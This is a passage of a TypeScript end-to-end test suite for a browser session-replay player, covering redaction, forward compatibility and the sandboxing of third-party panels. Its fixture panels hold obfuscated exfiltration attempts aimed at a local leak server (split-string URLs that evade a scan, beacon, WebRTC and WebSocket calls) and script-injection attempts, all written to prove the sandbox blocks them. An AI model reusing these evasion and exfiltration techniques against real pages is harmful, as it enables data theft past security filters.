// Replay-player keystone (RFC 0007 P2) — the end-to-end gate for the whole
// player half. One real Chrome plays both roles:
//
//   1. CAPTURE. browxai attaches to it (BYOB), drives a fixture page through
//      the real MCP handlers, and the P1 capture path records what happened —
//      `attachDomCapture` for the DOM stream, `src/replay/sources.ts` for the
//      agent's own timeline, `ReplayLog` + `writeArtifact` for the container.
//      Nothing is synthesised: the events come from handlers that really ran.
//   2. REVIEW. The built single-file player is opened over `file://` and driven
//      through browxai's own tools.
//
// What only a real browser can prove, and what a jsdom test structurally
// cannot:
//   - the single file opens from `file://` with no server. That is the entire
//     product constraint: a reviewer double-clicks it out of a CI artifact.
//   - rrweb's Replayer actually rebuilds the captured DOM inside its iframe,
//     with the fixture's real text in it — not just that a `<canvas>` appeared.
//   - the step list matches the actions browxai really performed.
//   - an unknown event type is marked and announced, and the replay still
//     plays. That is the forward-compatibility rule from `src/replay/schema.ts`
//     under test rather than asserted in a comment.
//   - a manifest panel runs in a sandboxed frame under a nonce policy, renders
//     over the real log, seeks the player through the channel, and cannot reach
//     the network by any of the spellings the manifest scan misses.
//   - the network / WS / console / coverage panels mount inside the built file,
//     correlate the log, resolve against the playhead, and render a redacted
//     field as the marker instead of as a blank or the raw object.

import { it, expect, beforeAll, afterAll } from "vitest";
import { spawn, type ChildProcess } from "node:child_process";
import { createSocket as createDatagram } from "node:dgram";
import { createServer as createSocket } from "node:net";
import { createServer as createHttp, type Server } from "node:http";
import { mkdtempSync, rmSync } from "node:fs";
import { readFile, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import type { AddressInfo } from "node:net";
import { chromium, type BrowserContext, type Browser, type Page } from "playwright-core";

import { createServer } from "../../src/server.js";
import { attachDomCapture, type DomCaptureHandle } from "../../src/replay/dom-capture.js";
import { ReplayLog } from "../../src/replay/log.js";
import { writeArtifact } from "../../src/replay/artifact.js";
import {
  actionCallEvent,
  annotateSpanEvent,
  consoleMessageEvent,
  createClock,
  netFailedEvent,
  netRequestEvent,
  netResponseEvent,
  pageErrorEvent,
  resultEvent,
  wsCloseEvent,
  wsFrameEvent,
  wsOpenEvent,
  type SourceContext,
} from "../../src/replay/sources.js";
import { DEFAULT_DROPPED_HEADERS, Redactor, ROOT_PATH } from "../../src/replay/redact.js";
import { SecretRegistry } from "../../src/util/secrets.js";
import {
  buildPlayerHtml,
  loadPanelDirectory,
  packPlayerHtml,
  PANELS_DIR,
} from "../../scripts/build-replay-player.js";
import { parsePanelManifest, type PanelManifest } from "../../src/replay/panel-manifest.js";
import { waitFor } from "./fixture.js";
import { engineGate, gatedDescribe } from "./keystone-gate.js";
import { useMemoryTmp } from "./support/memory-tmp.js";

const KEYSTONE_TIMEOUT = 180_000;

const MARKER = "REPLAY-PLAYER-MARKER";
const TYPED = "typed-into-the-form";
/** A value registered as a secret before capture. It is written into a URL, a
 *  header, console text and a stack, and it must not be readable anywhere in
 *  the player: the archive holds its `<PANEL_TOKEN>` alias instead. */
const SECRET = "keystone-secret-8f3a91c2";
const SECRET_ALIAS = "<PANEL_TOKEN>";
/** An event type this build has never heard of. The forward-compatibility gate. */
const FUTURE_TYPE = "telemetry/flamechart";

const PAGE = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>replay player fixture</title></head>
<body>
  <h1 id="title">${MARKER}</h1>
  <input data-testid="task-input" id="task" type="text" />
  <button data-testid="save-btn" id="save" type="button"
          onclick="document.getElementById('saved').textContent='Saved OK'">Save</button>
  <output data-testid="saved-state" id="saved">Unsaved</output>
</body></html>`;

interface Fixture {
  url: string;
  close: () => Promise<void>;
}

/** A server that nothing but a leaking panel would ever contact. It counts what
 *  reaches it three ways, because a request is only one way out of a page: HTTP
 *  requests, TCP connections (a preconnect opens one and sends no request) and
 *  UDP datagrams (WebRTC's STUN binding requests). */
interface LeakEvent {
  kind: "http-request" | "http-connection" | "tcp-connection" | "udp-datagram";
  method?: string;
  path?: string;
  /** The remote port: which client socket it was, so two events can be told apart. */
  source: number | undefined;
  /** What the request says about itself, enough to tell a frame navigation from
   *  a script fetch. */
  detail?: string;
}

interface LeakServer {
  /** Every event in order. */
  log: LeakEvent[];
  url: string;
  udpPort: number;
  /** A TCP listener that never speaks HTTP: a connection to it is a preconnect. */
  tcpPort: number;
  tcpConnections: number;
  requests: number;
  /** The path of every HTTP request, in order. */
  paths: string[];
  connections: number;
  datagrams: number;
  close: () => Promise<void>;
}

async function startLeakServer(): Promise<LeakServer> {
  const leak: LeakServer = {
    log: [],
    url: "",
    udpPort: 0,
    tcpPort: 0,
    tcpConnections: 0,
    requests: 0,
    paths: [],
    connections: 0,
    datagrams: 0,
    close: () => Promise.resolve(),
  };
  const http: Server = createHttp((req, res) => {
    leak.requests += 1;
    leak.paths.push(req.url ?? "");
    const header = (name: string): string => String(req.headers[name] ?? "-");
    leak.log.push({
      kind: "http-request",
      method: req.method ?? "?",
      path: req.url ?? "",
      source: req.socket.remotePort,
      detail: `dest=${header("sec-fetch-dest")} mode=${header("sec-fetch-mode")} referer=${header("referer")}`,
    });
    res.writeHead(204);
    res.end();
  });
  http.on("connection", (socket) => {
    leak.connections += 1;
    leak.log.push({ kind: "http-connection", source: socket.remotePort });
  });
  await new Promise<void>((resolve) => http.listen(0, "127.0.0.1", resolve));
  const tcp = createSocket((socket) => {
    leak.tcpConnections += 1;
    leak.log.push({ kind: "tcp-connection", source: socket.remotePort });
    socket.on("error", () => undefined);
  });
  await new Promise<void>((resolve) => tcp.listen(0, "127.0.0.1", resolve));
  leak.tcpPort = (tcp.address() as AddressInfo).port;
  const udp = createDatagram("udp4");
  udp.on("message", (_msg, rinfo) => {
    leak.datagrams += 1;
    leak.log.push({ kind: "udp-datagram", source: rinfo.port });
  });
  await new Promise<void>((resolve) => udp.bind(0, "127.0.0.1", resolve));
  leak.url = `http://127.0.0.1:${(http.address() as AddressInfo).port}`;
  leak.udpPort = udp.address().port;
  leak.close = async () => {
    udp.close();
    tcp.close();
    await new Promise<void>((resolve) => {
      http.closeAllConnections();
      http.close(() => resolve());
    });
  };
  return leak;
}

/** A case with a leak server of its own. Nothing another case or an earlier page
 *  sends can reach it, so every event on it belongs to this case, and the cases
 *  can run side by side. */
const leakCase = (run: (leak: LeakServer) => Promise<void>) => async (): Promise<void> => {
  const leak = await startLeakServer();
  try {
    await run(leak);
  } finally {
    await leak.close();
  }
};

/** Returns once something reached the leak server, or after `ms` with nothing.
 *  The settle window for a case that expects none. */
async function leakWindow(leak: LeakServer, ms: number): Promise<void> {
  await waitFor(() => leak.log.length > 0, {
    timeoutMs: ms,
    intervalMs: 50,
    what: "a request, connection or datagram on the leak server",
  }).catch(() => undefined);
}

/** The leak log as one line per event, for an assertion message. */
function describeLeaks(leak: LeakServer): string[] {
  return leak.log.map(
    (e) =>
      `${e.kind}${e.method ? ` ${e.method}` : ""}${e.path ? ` ${e.path}` : ""} from :${e.source ?? "?"}${e.detail ? ` (${e.detail})` : ""}`,
  );
}

/** Wait until the leak server saw nothing new for `quietMs`. */
async function goneQuiet(leak: LeakServer, quietMs: number): Promise<void> {
  let length = leak.log.length;
  let changed = Date.now();
  await waitFor(
    () => {
      if (leak.log.length !== length) {
        length = leak.log.length;
        changed = Date.now();
      }
      return Date.now() - changed >= quietMs;
    },
    { timeoutMs: 15_000, intervalMs: 100, what: "the leak server to go quiet" },
  ).catch(() => undefined);
}

/** Wait out the settle window, then require an empty log. The diff shows every
 *  event (kind, method, path, source port, fetch destination), so a failure in
 *  CI names what reached the server. */
async function expectNoLeak(leak: LeakServer, ms = LEAK_SETTLE_MS): Promise<void> {
  await leakWindow(leak, ms);
  expect(describeLeaks(leak), "events on the leak server").toEqual([]);
}

/** The leak window for a case that expects no leak. Long enough for a blocked
 *  navigation or a preconnect hint to have gone out if it was going to. */
const LEAK_SETTLE_MS = 3000;

/** A navigation request, if one was allowed, leaves within milliseconds. */
const NAV_SETTLE_MS = 2000;

async function startFixture(): Promise<Fixture> {
  const server: Server = createHttp((_req, res) => {
    res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    res.end(PAGE);
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address() as AddressInfo;
  return {
    url: `http://127.0.0.1:${port}`,
    close: () =>
      new Promise<void>((resolve) => {
        server.closeAllConnections();
        server.close(() => resolve());
      }),
  };
}

async function freePort(): Promise<number> {
  return new Promise((resolve, reject) => {
    const probe = createSocket();
    probe.once("error", reject);
    probe.listen(0, "127.0.0.1", () => {
      const { port } = probe.address() as { port: number };
      probe.close(() => resolve(port));
    });
  });
}

async function waitForCdp(url: string, proc: ChildProcess, stderr: () => string): Promise<void> {
  let exitedError: Error | undefined;
  try {
    await waitFor(
      async () => {
        try {
          if ((await fetch(`${url}/json/version`)).ok) return true;
        } catch {
          /* not up yet */
        }
        if (proc.exitCode !== null) {
          exitedError = new Error(
            `Chrome exited with code ${proc.exitCode}: ${stderr().trim() || "(silent)"}`,
          );
          return true;
        }
        return false;
      },
      { timeoutMs: 30_000, intervalMs: 50, what: "CDP endpoint" },
    );
  } catch {
    throw new Error(`CDP never came up: ${stderr().trim()}`);
  }
  if (exitedError) throw exitedError;
}

const chromeGate = engineGate("chromium");
const chromePath = chromeGate.path;
const describePlayer = gatedDescribe(chromeGate);

let fixture: Fixture;
let endpoint: string;
/** One connection to a second Chrome, which only holds player pages. */
let reviewer: Browser;
let workspace: string;
const chromes: Array<{ proc: ChildProcess; profileDir: string }> = [];
let restoreTmp: () => void = () => undefined;
const savedEnv: Record<string, string | undefined> = {};

/** Start a Chrome with a fresh profile and return its CDP endpoint. */
async function startChrome(): Promise<string> {
  const profileDir = mkdtempSync(join(tmpdir(), "browx-replay-player-profile-"));
  const port = await freePort();
  const url = `http://127.0.0.1:${port}`;
  const proc = spawn(
    chromePath,
    [
      "--headless=new",
      `--remote-debugging-port=${port}`,
      `--user-data-dir=${profileDir}`,
      "--no-first-run",
      "--no-default-browser-check",
      "--remote-allow-origins=*",
      "--no-sandbox",
      "--disable-dev-shm-usage",
      "about:blank",
    ],
    { stdio: ["ignore", "ignore", "pipe"] },
  );
  chromes.push({ proc, profileDir });
  let stderr = "";
  proc.stderr?.on("data", (c: Buffer) => {
    stderr += c.toString();
  });
  await waitForCdp(url, proc, () => stderr);
  return url;
}

beforeAll(async () => {
  restoreTmp = useMemoryTmp();
  for (const k of Object.keys(process.env)) {
    if (k.startsWith("BROWX_") && k !== "BROWX_CHANNEL") {
      savedEnv[k] = process.env[k];
      delete process.env[k];
    }
  }
  workspace = mkdtempSync(join(tmpdir(), "browx-replay-player-"));
  process.env.BROWX_WORKSPACE = workspace;
  // `file-io`: the review half opens the packed player through `navigate` from
  // a `file:` URL, which needs it. The player is written inside the workspace.
  process.env.BROWX_CAPABILITIES =
    "read,navigation,action,human,byob-attach,eval,self-approval,file-io";

  fixture = await startFixture();
  if (!chromeGate.run) return;

  endpoint = await startChrome();
  reviewer = await chromium.connectOverCDP(await startChrome());
}, KEYSTONE_TIMEOUT);

afterAll(async () => {
  restoreTmp();
  await reviewer?.close().catch(() => undefined);
  for (const { proc, profileDir } of chromes) {
    if (proc.exitCode === null) {
      const exited = new Promise((r) => proc.once("exit", r));
      proc.kill();
      await exited;
    }
    rmSync(profileDir, { recursive: true, force: true, maxRetries: 5 });
  }
  await fixture?.close();
  for (const [k, v] of Object.entries(savedEnv)) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
  }
  delete process.env.BROWX_WORKSPACE;
  delete process.env.BROWX_CAPABILITIES;
  if (workspace) rmSync(workspace, { recursive: true, force: true });
}, KEYSTONE_TIMEOUT);

type Call = <T>(name: string, args: Record<string, unknown>) => Promise<T>;

function callerFor(handlers: Record<string, (a: unknown) => Promise<unknown>>): Call {
  return async <T>(name: string, args: Record<string, unknown>): Promise<T> => {
    const fn = handlers[name];
    if (!fn) throw new Error(`replay-player keystone: no handler "${name}"`);
    const res = (await fn(args)) as { content: Array<{ text: string }> };
    return JSON.parse(res.content[0]?.text ?? "{}") as T;
  };
}

interface Captured {
  artifactPath: string;
  /** The actions the agent really performed, in order, with their verdicts. */
  expectedSteps: { tool: string; ok: boolean }[];
  failingStepIndex: number;
}

/**
 * Network, WebSocket and console events written through the REAL source
 * adapters in `src/replay/sources.ts`, so the payload shapes the panels read
 * are the ones capture emits and the redaction runs through the shipped
 * `Redactor` rather than a hand-written marker.
 *
 * What is synthesised here is the CDP input to those adapters. The live taps
 * that feed them during a session are capture-side wiring; this file is the
 * gate for the PLAYER half, and what it has to prove is what the four panels do
 * with a log that carries these shapes.
 *
 * The three requests are the three states the network panel has to tell apart:
 * one that completes, one that is still in flight when the log ends, and one
 * that fails.
 */
function recordPanelSources(log: ReplayLog, ctx: SourceContext, origin: string): void {
  log.append(
    netRequestEvent(ctx, {
      requestId: "r1",
      request: {
        url: `${origin}/api/items?key=${SECRET}`,
        method: "GET",
        // One header the redaction rules drop, one that carries a registered
        // secret and is masked to its alias: the pane has to tell them apart.
        headers: { authorization: `Bearer ${SECRET}`, "x-echo": SECRET, accept: "*/*" },
      },
      type: "XHR",
    }),
  );
  log.append(
    consoleMessageEvent(ctx, { type: "warning", text: `fixture console warning ${SECRET}` }),
  );
  log.append(wsOpenEvent(ctx, { requestId: "w1", url: `${origin.replace("http", "ws")}/live` }));
  log.append(
    netResponseEvent(ctx, {
      requestId: "r1",
      response: {
        url: `${origin}/api/items`,
        status: 200,
        headers: { "content-length": "4096", "set-cookie": "sid=secret", "x-echo": SECRET },
        mimeType: "application/json",
      },
      type: "XHR",
    }),
  );
  log.append(
    wsFrameEvent(ctx, {
      url: `${origin.replace("http", "ws")}/live`,
      dir: "recv",
      kind: "ws",
      payload: JSON.stringify({ token: "never-in-the-artifact" }),
    }),
  );
  log.append(
    netRequestEvent(ctx, {
      requestId: "r2",
      request: {
        url: `${origin}/api/slow`,
        method: "POST",
        hasPostData: true,
        postData: '{"q":1}',
      },
      type: "Fetch",
    }),
  );
  log.append(
    netRequestEvent(ctx, {
      requestId: "r3",
      request: { url: `${origin}/api/missing`, method: "GET" },
      type: "Fetch",
    }),
  );
  log.append(
    netFailedEvent(ctx, { requestId: "r3", errorText: "net::ERR_ABORTED", type: "Fetch" }),
  );
  log.append(
    pageErrorEvent(ctx, {
      text: `Uncaught TypeError: fixture page error ${SECRET}`,
      stack: `at fixture (${SECRET})`,
    }),
  );
  log.append(wsCloseEvent(ctx, { requestId: "w1", code: 1001, reason: "going away" }));
}

/**
 * Drive a browxai session against the fixture through the MCP handlers while
 * the P1 capture path records it, then write the `.browx`.
 */
async function captureSession(): Promise<Captured> {
  const server = await createServer({ attachCdp: endpoint, headless: true });
  const call = callerFor(server.handlers);
  const clockOrigin = Date.now();
  const clock = createClock(clockOrigin);
  // A redaction config a reviewer really can set, chosen so the artifact
  // carries both marker kinds the panels have to render: `content-length` in
  // the dropped headers (so the network panel has a size it must not show), and
  // "drop every body" (so a WS frame arrives as the marker, not as its text).
  const secrets = new SecretRegistry();
  secrets.register({ name: "PANEL_TOKEN", value: SECRET });
  const ctx: SourceContext = {
    clock,
    redact: new Redactor({
      headers: [...DEFAULT_DROPPED_HEADERS, "content-length"],
      bodyPaths: [ROOT_PATH],
      secrets,
    }),
  };

  const log = await ReplayLog.open({ workspaceRoot: workspace, path: "replay/events.jsonl" });
  let browser: Browser | undefined;
  let capture: DomCaptureHandle | undefined;
  const expectedSteps: { tool: string; ok: boolean }[] = [];

  /** One browxai tool call, both halves of its timeline entry recorded. */
  const step = async (tool: string, args: Record<string, unknown>): Promise<{ ok?: boolean }> => {
    // The target an element panel reads: the selector the agent acted on.
    const target = typeof args.selector === "string" ? { selector: args.selector } : undefined;
    log.append(actionCallEvent(ctx, { tool, args, ...(target ? { target } : {}) }));
    const outcome = await call<{ ok?: boolean; failure?: Record<string, unknown> }>(tool, args);
    log.append(resultEvent(ctx, tool, outcome));
    expectedSteps.push({ tool, ok: outcome.ok === true });
    return outcome;
  };

  try {
    let sawMarker = false;
    let sawTyped = false;
    let sawSaved = false;
    browser = await chromium.connectOverCDP(endpoint);
    const context = browser.contexts()[0] as BrowserContext;
    capture = await attachDomCapture(context, {
      clockOrigin,
      onEvent: (e) => {
        const payloadJson = JSON.stringify(e.payload);
        if (!sawMarker && payloadJson.includes(MARKER)) sawMarker = true;
        if (!sawTyped && payloadJson.includes(TYPED)) sawTyped = true;
        if (!sawSaved && payloadJson.includes("Saved OK")) sawSaved = true;
        void log.append(e);
      },
    });

    await call("approve_actions", { scopes: ["byob_action"], ttlSeconds: 600 });
    await call("open_session", { session: "capture", mode: "attached" });

    recordPanelSources(log, ctx, fixture.url);
    log.append(annotateSpanEvent(ctx, { label: "AC-SAVE", phase: "start" }));
    await step("navigate", { session: "capture", url: `${fixture.url}/` });
    await step("fill", {
      session: "capture",
      selector: '[data-testid="task-input"]',
      value: TYPED,
    });
    await step("click", { session: "capture", selector: '[data-testid="save-btn"]' });
    await step("verify_text", {
      session: "capture",
      selector: '[data-testid="saved-state"]',
      text: "Saved OK",
    });
    // The failure the reviewer is meant to jump to.
    const failingStepIndex = expectedSteps.length;
    await step("verify_text", {
      session: "capture",
      selector: '[data-testid="saved-state"]',
      text: "This text is never on the page",
    });
    log.append(annotateSpanEvent(ctx, { label: "AC-SAVE", phase: "end" }));
    // Entered and never left: the coverage view has to show this as unclosed,
    // which is the signal a summary counting only closed spans would hide.
    log.append(annotateSpanEvent(ctx, { label: "AC-UNFINISHED", phase: "start" }));

    // An event type from a browxai that does not exist yet, written straight
    // into the log the way a future capture source or a plugin would.
    log.record(FUTURE_TYPE, { frames: [1, 2, 3] }, { v: 4 });

    // Wait until rrweb's async exposeBinding has delivered the full snapshot,
    // the typed input value, and the post-click mutation into the log.
    await waitFor(() => sawMarker && sawTyped && sawSaved, {
      timeoutMs: 15_000,
      intervalMs: 25,
      what: "rrweb DOM capture events",
    });
    await capture.detach();
    const stats = await log.close();
    expect(stats.counts["dom/rrweb"] ?? 0).toBeGreaterThan(0);

    const written = await writeArtifact({
      workspaceRoot: workspace,
      path: "replay/session-replay.browx",
      manifest: {
        schemaVersion: 1,
        sessionId: "capture",
        clockOrigin,
        tier: "replay",
        browxaiVersion: "keystone",
        engine: "chromium",
        counts: stats.counts,
        ...(stats.truncated ? { truncated: stats.truncated } : {}),
      },
      events: await readFile(stats.path),
    });
    return { artifactPath: written.path, expectedSteps, failingStepIndex };
  } finally {
    await capture?.detach().catch(() => undefined);
    await browser?.close().catch(() => undefined);
    await server.shutdown().catch(() => undefined);
  }
}

/** An artifact whose recorded page points every kind of subresource at the leak
 *  server: in the first snapshot, and again in a node added later. */
async function remoteAssetsArtifact(leak: LeakServer, name: string): Promise<string> {
  const clockOrigin = Date.now() - 10_000;
  const at = (path: string): string => `${leak.url}/recorded/${path}`;
  let id = 1;
  const el = (
    tagName: string,
    attributes: Record<string, unknown> = {},
    childNodes = [] as unknown[],
  ) => ({
    type: 2,
    tagName,
    attributes,
    childNodes,
    id: id++,
  });
  const text = (textContent: string) => ({ type: 3, textContent, id: id++ });
  const css =
    `@import url("${at("import.css")}");` +
    `@font-face { font-family: remote; src: url("${at("face.woff2")}"); }` +
    `body { font-family: remote; background: url("${at("background.png")}"); }`;
  const head = el("head", {}, [
    el("link", { rel: "stylesheet", href: at("sheet.css") }),
    el("link", { rel: "preload", as: "image", href: at("preload.png") }),
    el("link", { rel: "prefetch", href: at("prefetch.html") }),
    el("link", { rel: "preconnect", href: `http://127.0.0.1:${leak.tcpPort}` }),
    el("style", { _cssText: css }),
  ]);
  const body = el("body", {}, [
    el("p", { id: "recorded" }, [text(MARKER)]),
    el("p", { style: `background-image: url("${at("inline.png")}")` }, [text("inline")]),
    el("img", { src: at("img.png") }),
    el("img", { srcset: `${at("srcset.png")} 1x` }),
    el("video", { src: at("video.mp4"), poster: at("poster.png"), preload: "auto" }),
    el("object", { data: at("object.html") }),
  ]);
  const html = el("html", {}, [head, body]);
  const added = el("img", { src: at("added.png"), id: "added" });
  const payloads = [
    { type: 4, data: { href: leak.url, width: 800, height: 600 } },
    {
      type: 2,
      data: {
        node: { type: 0, childNodes: [html], id: id++ },
        initialOffset: { left: 0, top: 0 },
      },
    },
    {
      type: 3,
      data: {
        source: 0,
        texts: [],
        attributes: [],
        removes: [],
        adds: [{ parentId: body.id, nextId: null, node: added }],
      },
    },
  ];
  return domArtifact(name, clockOrigin, payloads);
}

/** An artifact whose recorded page opens a modal dialog after its snapshot. */
async function modalDialogArtifact(): Promise<string> {
  const node = (id: number, tagName: string, childNodes: unknown[] = []) => ({
    type: 2,
    tagName,
    attributes: {},
    childNodes,
    id,
  });
  const label = { type: 3, textContent: "Recorded button", id: 7 };
  const dialog = node(5, "dialog", [node(6, "button", [label])]);
  const html = node(2, "html", [node(3, "head"), node(4, "body", [dialog])]);
  return domArtifact("modal-dialog", Date.now() - 10_000, [
    { type: 4, data: { href: "https://recorded.example/", width: 800, height: 600 } },
    {
      type: 2,
      data: {
        node: { type: 0, childNodes: [html], id: 1 },
        initialOffset: { left: 0, top: 0 },
      },
    },
    {
      type: 3,
      data: {
        source: 0,
        texts: [],
        attributes: [{ id: 5, attributes: { open: "", rr_open_mode: "modal" } }],
        removes: [],
        adds: [],
      },
    },
  ]);
}

/** Write an artifact with `payloads` as its DOM stream, 10 ms apart, and one step
 *  after them. */
async function domArtifact(
  name: string,
  clockOrigin: number,
  payloads: readonly object[],
): Promise<string> {
  const log = await ReplayLog.open({
    workspaceRoot: workspace,
    path: `replay/${name}.jsonl`,
    clockOrigin,
  });
  payloads.forEach((p, i) =>
    log.append({
      t: i * 10,
      type: "dom/rrweb",
      v: 1,
      payload: { ...p, timestamp: clockOrigin + i * 10 },
    }),
  );
  // Later than the DOM stream, so its step seeks past all of it.
  log.append({
    t: 100,
    type: "action/call",
    v: 1,
    payload: { tool: "click", args: {} },
  });
  log.append({ t: 110, type: "action/result", v: 1, payload: { tool: "click", ok: true } });
  const stats = await log.close();
  const written = await writeArtifact({
    workspaceRoot: workspace,
    path: `replay/${name}.browx`,
    manifest: {
      schemaVersion: 1,
      sessionId: name,
      clockOrigin,
      tier: "replay",
      browxaiVersion: "keystone",
      engine: "chromium",
      counts: stats.counts,
    },
    events: await readFile(stats.path),
  });
  return written.path;
}

/** Build the real single-file player and embed the artifact in it. */
async function packPlayer(
  artifactPath: string,
  name: string,
  extraPanels: readonly PanelManifest[] = [],
  options: { stripTrustedTypes?: boolean } = {},
): Promise<string> {
  let shell = await buildPlayerHtml({ extraPanels });
  expect(shell).not.toContain("__BROWX_");
  if (options.stripTrustedTypes) {
    // A test-only copy of the player whose panel policy has no Trusted Types
    // directives, so the runtime's own guards are the only layer left. The
    // shipped player is untouched. The directives are string literals in the
    // bundle, so a bundle that no longer contains them fails here loudly.
    const stripped = shell
      .replace(/require-trusted-types-for 'script'/g, "form-action 'none'")
      .replace(/trusted-types 'none'/g, "form-action 'none'");
    expect(stripped).not.toBe(shell);
    expect(stripped).not.toContain("trusted-types");
    shell = stripped;
  } else {
    expect(shell).toContain("require-trusted-types-for 'script'");
  }
  // Self-contained is the product constraint, so it is asserted rather than
  // assumed. Markup only: inlined script bodies are full of `src=` in string
  // literals, and a substring match over the whole file would fail on those
  // instead of on a real external reference.
  const markup = shell
    .replace(/<script[\s\S]*?<\/script>/gi, "")
    .replace(/<style[\s\S]*?<\/style>/gi, "")
    // The one allowed href: it names no resource.
    .replace('<base href="about:blank" />', "");
  expect(markup).not.toMatch(/\s(?:src|href)\s*=/);
  const styles = shell.match(/<style[\s\S]*?<\/style>/gi)?.join("") ?? "";
  expect(styles).not.toMatch(/@import|url\(/i);
  const packed = packPlayerHtml(shell, await readFile(artifactPath));
  const out = join(workspace, name);
  await writeFile(out, packed, "utf8");
  return pathToFileURL(out).href;
}

/** The packed player in a page of its own, driven through Playwright. A manifest
 *  panel runs in a sandboxed frame with an opaque origin, which `eval_js` from
 *  the player page cannot reach and a frame locator can.
 *
 *  The page lives in a fresh context of the second Chrome. The first one carries
 *  the init script the capture half installed, and that script keeps recording
 *  every page and frame opened in it, including the replay frame and the panel
 *  frames, which is not what a reviewer's browser does. */
async function openPlayerPage(url: string): Promise<{ page: Page; done: () => Promise<void> }> {
  const context = await reviewer.newContext();
  const page = await context.newPage();
  await page.goto(url);
  await page.waitForSelector('body[data-player-state="ready"]', { timeout: 30_000 });
  return {
    page,
    done: async () => {
      await context.close().catch(() => undefined);
    },
  };
}

/** The player asks before it runs a panel that is not part of browxai. Approve
 *  the next `count` questions. */
async function approvePanels(page: Page, count: number): Promise<void> {
  for (let i = 0; i < count; i++) {
    await page.locator("dialog.panel-consent[open] .panel-consent-run").click({ timeout: 30_000 });
  }
}

function panelFrom(id: string, script: string): PanelManifest {
  const parsed = parsePanelManifest({
    manifestVersion: 1,
    id,
    title: id,
    version: "1.0.0",
    author: "keystone",
    data: { eventTypes: ["console/message"], minTier: "actions" },
    extensionPoints: ["list"],
    entry: { script },
  });
  if (!parsed.ok) {
    throw new Error(`the ${id} fixture must pass the manifest scan: ${parsed.errors.join("; ")}`);
  }
  return parsed.manifest;
}

/** A URL spelled so the manifest scan, which matches plain `http://`, does not
 *  see it. The panel joins the pieces at run time, which is what a hostile
 *  panel does. */
const hostile = (url: string): string => `['ht', 'tp://${new URL(url).host}'].join('')`;

/** What a panel without an error path of its own does to report: it throws the
 *  tally, and the player shows the message in the panel's tab. */
const REPORT = "Promise.reject(new Error(JSON.stringify(out)));";

/** Looks for the player's URL everywhere a base URL shows up in a panel, and
 *  reports the values that name the player file or its fragment. The report is
 *  cut at a few hundred characters, so it carries only what leaked. */
function baseUrlPanel(): PanelManifest {
  return panelFrom(
    "base-url",
    `registerPanel({ mount() {
    const seen = [];
    const look = (read) => { try { seen.push(String(read())); } catch (e) {} };
    const all = () => {
      look(() => document.baseURI);
      look(() => document.getElementById('root').baseURI);
      look(() => document.URL);
      look(() => document.referrer);
      look(() => document.implementation.createHTMLDocument('').baseURI);
      look(() => new Document().baseURI);
      look(() => {
        const a = document.createElement('a');
        a.setAttribute('href', '#row');
        return a.href;
      });
    };
    all();
    for (const el of document.querySelectorAll('base')) el.remove();
    all();
    const out = {
      base: document.baseURI,
      leaked: seen.filter((v) => v.includes('.html') || v.includes('idle=skip')),
    };
    ${REPORT}
  } });`,
  );
}

/** Tries every route to the leak server that a script can build from strings.
 *  Reports what each attempt did once all of them settled. */
function channelsPanel(leak: LeakServer): PanelManifest {
  return panelFrom(
    "channels",
    `registerPanel({ mount() {
    const target = ${hostile(leak.url)} + '/channels';
    const out = {};
    const attempt = (name, run) => new Promise((resolve) => {
      try { run((v) => { out[name] = v; resolve(); }); } catch (e) { out[name] = 'blocked'; resolve(); }
    });
    const construct = (name, ...args) => (done) => { new window[name](...args); done('constructed'); };
    const jobs = [
      attempt('fetch', (done) => window['fe' + 'tch'](target).then(() => done('LOADED'), () => done('blocked'))),
      attempt('xhr', (done) => {
        const x = new window['XMLHttp' + 'Request']();
        x.onerror = () => done('blocked');
        x.onload = () => done('LOADED');
        x.open('GET', target);
        x.send();
      }),
      attempt('eval', (done) => { (0, eval)('1 + 1'); done('ran'); }),
      attempt('function', (done) => { new Function('return 1')(); done('ran'); }),
      attempt('image', (done) => {
        const i = new Image();
        i.onerror = () => done('blocked');
        i.onload = () => done('LOADED');
        i.src = target;
      }),
      attempt('beacon', (done) => { done(navigator['send' + 'Beacon'](target, 'x') ? 'queued' : 'blocked'); }),
      attempt('webrtc', (done) => {
        const pc = new window['RTC' + 'PeerConnection']({ iceServers: [{ urls: 'stu' + 'n:127.0.0.1:${leak.udpPort}' }] });
        pc.createDataChannel('x');
        pc.createOffer().then((o) => pc.setLocalDescription(o)).then(() => done('constructed'), () => done('constructed'));
      }),
      attempt('webrtcPrefixed', construct('webkitRTC' + 'PeerConnection')),
      attempt('websocket', construct('Web' + 'Socket', target.replace('ht' + 'tp', 'w' + 's'))),
      attempt('eventsource', construct('Event' + 'Source', target)),
      attempt('worker', construct('Wor' + 'ker', 'x.js')),
      attempt('linkElement', (done) => { document.createElement('link'); done('created'); }),
      attempt('iframeElement', (done) => { document.createElement('iframe'); done('created'); }),
    ];
    Promise.all(jobs).then(() => { ${REPORT} });
  } });`,
  );
}

/** Tries to put a script on the page by reusing whatever a nonce policy would
 *  have handed it. With hash sources there is no nonce to find, and a script
 *  that is not one of the two the player wrote is not allowed to run. */
function injectPanel(): PanelManifest {
  return panelFrom(
    "inject",
    `const current = document.currentScript;
  registerPanel({ mount() {
    const out = {};
    const seen = (current && current.nonce) || (document.querySelector('script[nonce]') || {}).nonce || '';
    out.nonceSeen = seen ? 'present' : 'empty';
    const run = (name, build) => new Promise((resolve) => {
      window.__injected = false;
      try {
        const s = document.createElement('script');
        build(s, (v) => { out[name] = v; resolve(); });
        document.head.appendChild(s);
        if (!s.src) { out[name] = window.__injected ? 'RAN' : 'blocked'; resolve(); }
      } catch (e) { out[name] = 'blocked'; resolve(); }
    });
    Promise.all([
      run('withNonce', (s) => { if (seen) s.setAttribute('nonce', seen); s.textContent = 'window.__injected = true'; }),
      run('withoutNonce', (s) => { s.textContent = 'window.__injected = true'; }),
      run('dataUrl', (s, done) => {
        s.src = 'data:text/javascript,window.__injected%3Dtrue';
        s.onerror = () => done('blocked');
        s.onload = () => done(window.__injected ? 'RAN' : 'loaded');
      }),
    ]).then(() => { ${REPORT} });
  } });`,
  );
}

/** Adds a preconnect and a dns-prefetch to the leak server through markup. This
 *  is a documented limit, not a guarantee. In Chromium, Trusted Types makes the
 *  string-to-markup sink throw, so nothing is inserted. In an engine that does
 *  not enforce them the runtime has frozen the same sinks, and as a last line
